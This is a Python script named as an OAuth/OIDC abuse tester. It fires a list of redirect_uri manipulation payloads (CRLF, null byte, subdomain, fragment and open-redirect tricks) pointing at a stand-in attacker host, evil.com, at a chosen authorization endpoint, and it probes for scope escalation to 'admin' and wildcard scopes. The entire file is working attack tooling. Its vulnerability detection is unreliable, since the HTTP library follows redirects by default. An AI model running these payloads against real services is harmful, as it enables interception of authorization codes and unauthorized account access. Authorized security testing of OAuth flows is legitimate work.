#!/usr/bin/env python3
"""
oauth_tester.py — OAuth/OIDC flow abuse tester
Usage: python3 oauth_tester.py --client-id ID --redirect-uri https://evil.com --target https://target.com/oauth/authorize
"""

import sys
import json
import urllib.request
import urllib.parse
import argparse

def test_redirect_uri_manipulation(base_url, client_id, legit_redirect, evil_redirect):
    """Test if redirect_uri can be manipulated."""
    tests = [
        ("Exact evil", evil_redirect),
        ("Subdomain", evil_redirect.replace("evil.com", "target.com.evil.com")),
        ("Path traversal", legit_redirect + "/../evil"),
        ("Double slash", legit_redirect.replace("https://", "https:///") + "@evil.com"),
        ("Fragment", legit_redirect + "#@evil.com"),
        ("Query injection", legit_redirect + "?next=evil.com"),
        ("Open redirect chain", legit_redirect + "?redirect=" + urllib.parse.quote(evil_redirect)),
        ("Unicode", legit_redirect.replace(".", "。") ),
        ("Encoded", urllib.parse.quote(evil_redirect)),
        ("CRLF", legit_redirect + "%0d%0aLocation:evil.com"),
        ("Null byte", legit_redirect + "%00.evil.com"),
        ("Semicolon", legit_redirect + ";evil.com"),
        ("Backslash", legit_redirect + "\\@evil.com"),
        ("Mixed case", legit_redirect.replace("target", "TARGET")),
        ("Trailing dot", legit_redirect + "."),
    ]

    print(f"[*] Testing redirect_uri manipulation")
    print(f"    Legit: {legit_redirect}")
    print(f"    Evil:  {evil_redirect}")
    print(f"{'='*70}")

    for name, payload in tests:
        params = {
            "client_id": client_id,
            "redirect_uri": payload,
            "response_type": "code",
            "scope": "openid profile email",
        }
        url = f"{base_url}?{urllib.parse.urlencode(params)}"
        try:
            req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0"})
            with urllib.request.urlopen(req, timeout=8) as resp:
                location = resp.headers.get("Location", "")
                status = resp.status
                if evil_redirect in location or "evil" in location:
                    print(f"  [+] VULN: {name}")
                    print(f"      Redirect: {location}")
                else:
                    print(f"  [-] {name}: {status} (no redirect to evil)")
        except urllib.error.HTTPError as e:
            location = e.headers.get("Location", "")
            if evil_redirect in location:
                print(f"  [+] VULN: {name}")
                print(f"      Redirect: {location}")
            else:
                print(f"  [-] {name}: {e.code}")
        except Exception as e:
            print(f"  [!] {name}: error {str(e)[:50]}")

def test_scope_escalation(base_url, client_id, redirect_uri):
    """Test if we can escalate scopes."""
    scopes = [
        "openid",
        "openid profile",
        "openid profile email",
        "openid profile email offline_access",
        "openid profile email admin",
        "openid profile email *",
        "openid profile email read write delete",
        "openid profile email manage",
    ]

    print(f"\n[*] Testing scope escalation")
    print(f"{'='*70}")

    for scope in scopes:
        params = {
            "client_id": client_id,
            "redirect_uri": redirect_uri,
            "response_type": "code",
            "scope": scope,
        }
        url = f"{base_url}?{urllib.parse.urlencode(params)}"
        try:
            req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0"})
            with urllib.request.urlopen(req, timeout=8) as resp:
                print(f"  [+] ACCEPTED: '{scope}'")
        except urllib.error.HTTPError as e:
            if e.code not in (400, 401, 403):
                print(f"  [!] {e.code}: '{scope}'")
        except Exception:
            pass

def main():
    parser = argparse.ArgumentParser(description="OAuth/OIDC abuse tester")
    parser.add_argument("--client-id", required=True)
    parser.add_argument("--redirect-uri", required=True)
    parser.add_argument("--target", required=True)
    parser.add_argument("--evil", default="https://evil.com/callback")

    args = parser.parse_args()

    test_redirect_uri_manipulation(args.target, args.client_id, args.redirect_uri, args.evil)
    test_scope_escalation(args.target, args.client_id, args.redirect_uri)

if __name__ == "__main__":
    main()